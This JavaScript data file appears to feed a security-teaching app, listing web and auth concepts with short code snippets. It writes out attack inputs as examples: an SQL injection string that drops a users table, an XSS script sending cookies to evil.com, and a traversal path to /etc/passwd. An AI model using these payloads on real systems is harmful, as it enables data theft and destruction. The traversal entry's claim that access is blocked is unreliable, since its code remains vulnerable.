export const securityConcepts = [
  // WEB SECURITY
  {
    title: 'OWASP Top 10',
    category: 'Web Security',
    desc: 'The Open Web Application Security Project. The 10 most critical security risks to web applications (Injection, Broken Auth, Sensitive Data Exposure).',
    code: `// Rule 1: Never trust user input.\n// Rule 2: Least privilege access.`,
    output: 'The global standard for secure coding.'
  },
  {
    title: 'SQL Injection (SQLi)',
    category: 'Web Security',
    desc: 'When an attacker inserts malicious SQL commands into an input field to destroy or steal your database.',
    code: `// BAD: (Attacker types "' OR 1=1; DROP TABLE users;")\nconst query = "SELECT * FROM users WHERE email = '" + req.body.email + "'";\n\n// GOOD (Parameterized Query):\nconst query = "SELECT * FROM users WHERE email = $1";\nawait db.query(query, [req.body.email]);`,
    output: 'The database treats the attacker\'s input purely as a string, not as a command.'
  },
  {
    title: 'XSS (Cross-Site Scripting)',
    category: 'Web Security',
    desc: 'When an attacker injects malicious JavaScript into your website (e.g., in a blog comment) that runs in other users\' browsers to steal their cookies.',
    code: `// Attacker posts comment: <script>fetch('evil.com?c='+document.cookie)</script>\n// React automatically escapes this by default!\nreturn <div>{comment}</div>; // Safe\n\n// Dangerous in React:\nreturn <div dangerouslySetInnerHTML={{ __html: comment }} />`,
    output: 'React escapes the tags to literally display `<script>` on screen instead of running it.'
  },
  {
    title: 'CSRF (Cross-Site Request Forgery)',
    category: 'Web Security',
    desc: 'When an attacker tricks you into clicking a link that secretly makes a state-changing request to your bank while you are logged in.',
    code: `// Prevention: Anti-CSRF Tokens or SameSite Cookies\nres.cookie('sessionId', token, {\n  httpOnly: true,\n  secure: true,\n  sameSite: 'Strict' // Prevents CSRF completely\n});`,
    output: 'The browser refuses to send the cookie if the request did not originate from your domain.'
  },
  {
    title: 'Directory Traversal',
    category: 'Web Security',
    desc: 'Attacker manipulates file paths to access secret files on your server (like /etc/passwd).',
    code: `// Attacker sends URL: https://site.com/files?name=../../../etc/passwd\nconst filePath = path.join(__dirname, req.query.name);\n// Solution: Always validate and sanitize the path before reading.`,
    output: 'Blocks access to root server files.'
  },

  // AUTHENTICATION
  {
    title: 'Password Hashing (bcrypt, argon2)',
    category: 'Auth Security',
    desc: 'NEVER store plain-text passwords in the database. Hashes convert passwords into irreversible scrambled strings.',
    code: `const bcrypt = require('bcrypt');\nconst hash = await bcrypt.hash('myPassword123', 10);\n// $2b$10$wI8CG63nK0g/G...`,
    output: 'If the database is hacked, the passwords remain unreadable.'
  },
  {
    title: 'JWT (JSON Web Tokens) Best Practices',
    category: 'Auth Security',
    desc: 'Stateless authentication tokens. Never put sensitive data (passwords, SSNs) inside the JWT payload because anyone can decode it.',
    code: `// BAD: jwt.sign({ password: "123" }, secret);\n// GOOD: jwt.sign({ userId: 45 }, secret, { expiresIn: '15m' });`,
    output: 'JWT is securely signed. If modified, the signature becomes invalid.'
  },
  {
    title: 'OAuth2 & OpenID Connect',
    category: 'Auth Security',
    desc: 'Delegated authorization. Allows users to "Log in with Google" without giving you their Google password.',
    code: `// 1. User redirects to Google\n// 2. User approves access\n// 3. Google redirects back with an Authorization Code\n// 4. Server swaps Code for an Access Token`,
    output: 'Seamless, secure third-party login.'
  },

  // NETWORK & APP SECURITY
  {
    title: 'HTTPS / TLS / SSL',
    category: 'Network Security',
    desc: 'Encrypts the data traveling between the user\'s browser and your server so hackers on public Wi-Fi cannot read it.',
    code: `// Let's Encrypt provides free TLS certificates\nsudo certbot --nginx -d mysite.com`,
    output: 'The padlock appears in the browser. HTTP becomes HTTPS.'
  },
  {
    title: 'Security Headers (CSP, HSTS)',
    category: 'Application Security',
    desc: 'HTTP headers that force the browser to behave securely.',
    code: `// Helmet.js for Node\nconst helmet = require('helmet');\napp.use(helmet());\n\n// Sets Strict-Transport-Security (HSTS) forcing HTTPS\n// Sets Content-Security-Policy (CSP) blocking external scripts`,
    output: 'Massively reduces the risk of XSS and clickjacking.'
  },
  {
    title: 'Secrets Management',
    category: 'Application Security',
    desc: 'Never hardcode API keys or database passwords in your source code (GitHub). Use Environment Variables (.env) or Vaults.',
    code: `// BAD: const db = connect('postgres://admin:pass123@db.com');\n// GOOD: const db = connect(process.env.DATABASE_URL);`,
    output: 'Keys are injected at runtime by the server environment.'
  }
];
